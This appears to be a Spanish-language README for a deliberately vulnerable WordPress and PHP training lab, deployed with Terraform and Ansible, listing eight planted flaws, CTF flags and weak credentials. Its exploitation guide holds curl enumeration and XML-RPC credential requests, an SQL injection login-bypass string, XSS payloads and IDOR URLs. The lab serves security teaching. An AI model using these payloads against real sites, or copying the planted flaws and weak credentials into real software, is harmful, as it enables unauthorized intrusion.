# WordPress & SecurePanel Vulnerable Lab

Laboratorio de pentesting automatizado con **Terraform + Ansible** para estudiantes de ciberseguridad. Despliega un entorno completo con **8 vulnerabilidades explotables** en un solo comando.

## Arquitectura

```
┌─────────────────────────────────────────────────┐
│              DigitalOcean Droplet               │
│              Ubuntu 22.04 LTS                   │
│                                                 │
│  ┌─────────────────┐  ┌──────────────────────┐  │
│  │   WordPress 6.x │  │   SecurePanel v3.2   │  │
│  │   /wordpress     │  │   /vuln-app         │  │
│  │                  │  │                     │  │
│  │ • Enumeración    │  │ • SQL Injection     │  │
│  │ • XML-RPC        │  │ • Stored XSS        │  │
│  │ • WP GDPR 1.4.2  │  │ • Reflected XSS     │  │
│  │ • Flag.txt       │  │ • IDOR              │  │
│  └─────────────────┘  └──────────────────────┘  │
│                                                 │
│  Apache 2.4 · PHP 8.1 · MySQL 8.0               │
└─────────────────────────────────────────────────┘
```

## Vulnerabilidades

| #   | Tipo                                    | Ubicación                        | Nivel      | CVSS |
| --- | --------------------------------------- | -------------------------------- | ---------- | ---- |
| 1   | Enumeración de usuarios                 | `/wordpress/wp-json/wp/v2/users` | Básico     | 5.3  |
| 2   | Acceso a archivos sensibles             | `/wordpress/flag.txt`            | Básico     | 7.5  |
| 3   | XML-RPC Brute Force                     | `/wordpress/xmlrpc.php`          | Intermedio | 6.5  |
| 4   | Plugin vulnerable (WP GDPR 1.4.2)       | WordPress plugins                | Intermedio | 8.2  |
| 5   | SQL Injection (Login Bypass)            | `/vuln-app/index.php`            | Intermedio | 9.8  |
| 6   | Stored XSS                              | `/vuln-app/dashboard.php`        | Intermedio | 6.1  |
| 7   | Reflected XSS                           | `/vuln-app/search.php`           | Básico     | 6.1  |
| 8   | IDOR (Insecure Direct Object Reference) | `/vuln-app/profile.php?id=`      | Básico     | 6.5  |

## Flags CTF

| Flag                                 | Ubicación                            | Cómo obtenerla          |
| ------------------------------------ | ------------------------------------ | ----------------------- |
| `FLAG{wordpress_lab_pwned}`          | `/wordpress/flag.txt`                | Acceso directo por HTTP |
| `FLAG{vuln_app_hacked}`              | `/vuln-app/flag.txt`                 | Acceso directo por HTTP |
| `FLAG{sql_injection_master}`         | BD `vuln_app` → tabla `users` id=1   | SQL Injection o IDOR    |
| `FLAG{database_dumped_successfully}` | BD `vuln_app` → tabla `secrets` id=1 | SQL Injection (UNION)   |
| `FLAG{r00t_access_granted}`          | `/root/root_flag.txt`                | Escalada de privilegios |

## Requisitos

- [Terraform](https://www.terraform.io/downloads) >= 1.3.0
- [Ansible](https://docs.ansible.com/ansible/latest/installation_guide/) >= 2.17
- Token de [DigitalOcean](https://cloud.digitalocean.com/account/api/tokens)
- SSH key registrada en DigitalOcean

## Instalación rápida

### 1. Clonar repositorio

```bash
git clone https://github.com/edsuarezs-escolme/wp-vuln-lab.git
cd wp-vuln-lab
```

### 2. Configurar Terraform

```bash
cd terraform
cp terraform.tfvars.example terraform.tfvars
```

Edita `terraform.tfvars`:

```hcl
do_token            = "dop_v1_TU_TOKEN_AQUI"
region              = "nyc1"
droplet_size        = "s-1vcpu-1gb"
ssh_key_fingerprint = "TU_SSH_KEY"
```

### 3. Desplegar infraestructura

```bash
terraform init
terraform apply
```

### 4. Ejecutar Ansible

```bash
cd ../ansible
ansible-playbook -i inventory.ini playbook.yml
```

### 5. Acceder al lab

| Servicio        | URL                              |
| --------------- | -------------------------------- |
| Landing         | `http://{IP}`                    |
| WordPress       | `http://{IP}/wordpress`          |
| WordPress Admin | `http://{IP}/wordpress/wp-admin` |
| SecurePanel     | `http://{IP}/vuln-app`           |

## Credenciales

| Servicio    | Usuario   | Contraseña  | Rol           |
| ----------- | --------- | ----------- | ------------- |
| WordPress   | `admin`   | `admin123`  | Administrator |
| WordPress   | `student` | `12345`     | Subscriber    |
| SecurePanel | `admin`   | `admin123`  | admin         |
| SecurePanel | `john`    | `password1` | user          |
| SecurePanel | `maria`   | `letmein`   | user          |
| SecurePanel | `carlos`  | `qwerty`    | moderator     |
| SecurePanel | `student` | `12345`     | user          |

## Guía de explotación

### Vulnerabilidad 1: Enumeración de usuarios

```bash
curl -s http://{IP}/wordpress/wp-json/wp/v2/users | python3 -m json.tool | grep slug
```

### Vulnerabilidad 2: Acceso a archivos sensibles

```bash
curl -s http://{IP}/wordpress/flag.txt
```

### Vulnerabilidad 3: XML-RPC Brute Force

```bash
curl -X POST http://{IP}/wordpress/xmlrpc.php -d '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>admin123</string></value></param></params></methodCall>'
```

### Vulnerabilidad 5: SQL Injection (Login Bypass)

En el login de SecurePanel (`/vuln-app/`):

```
Username: ' OR '1'='1' -- -
Password: x
```

### Vulnerabilidad 6: Stored XSS

En el dashboard de SecurePanel, escribe en el campo de comentarios:

```html
<script>alert('XSS Hackeado!')</script>
```

### Vulnerabilidad 7: Reflected XSS

```
http://{IP}/vuln-app/search.php?q=<script>alert('Reflected XSS')</script>
```

### Vulnerabilidad 8: IDOR

```
http://{IP}/vuln-app/profile.php?id=1
http://{IP}/vuln-app/profile.php?id=2
http://{IP}/vuln-app/profile.php?id=3
```

## Estructura del proyecto

```
wp-vuln-lab/
├── terraform/
│   ├── main.tf                    # Droplet + Firewall + inventory
│   ├── terraform.tfvars.example   # Variables de ejemplo
│   └── terraform.tfvars           # Variables reales (git-ignored)
├── ansible/
│   ├── playbook.yml               # Playbook principal
│   ├── inventory.ini              # Inventario (auto-generado por Terraform)
│   ├── ansible.cfg                # Configuración Ansible
│   ├── group_vars/
│   │   └── all.yml                # Variables del lab
│   └── roles/
│       └── wordpress-vuln/
│           ├── tasks/
│           │   └── main.yml       # Tareas (WordPress + SecurePanel)
│           ├── handlers/
│           │   └── main.yml       # Handlers (restart apache)
│           └── templates/
│               ├── wordpress.conf.j2
│               ├── wp-config.php.j2
│               ├── htaccess.j2
│               └── landing.html.j2
├── .gitignore
└── README.md
```

## Limpiar recursos

Para destruir el Droplet y dejar de pagar:

```bash
cd terraform
terraform destroy
```

## Costos

- Droplet `s-1vcpu-1gb`: ~$6/mes
- Recuerda ejecutar `terraform destroy` cuando termines

## Disclaimer

> **Este laboratorio está diseñado ÚNICAMENTE con propósitos educativos.**
> Está PROHIBIDO utilizar estas técnicas en sistemas que no sean de tu propiedad o sin autorización explícita.
> El uso no autorizado es ILEGAL.
> Usa este conocimiento responsablemente y éticamente.

## Autor

Edward Suárez - instagram: [@distopia.personal](https://www.instagram.com/distopia.personal) - GitHub: [edsuarezs](https://github.com/edsuarezs)

## Licencia

Uso educativo únicamente.
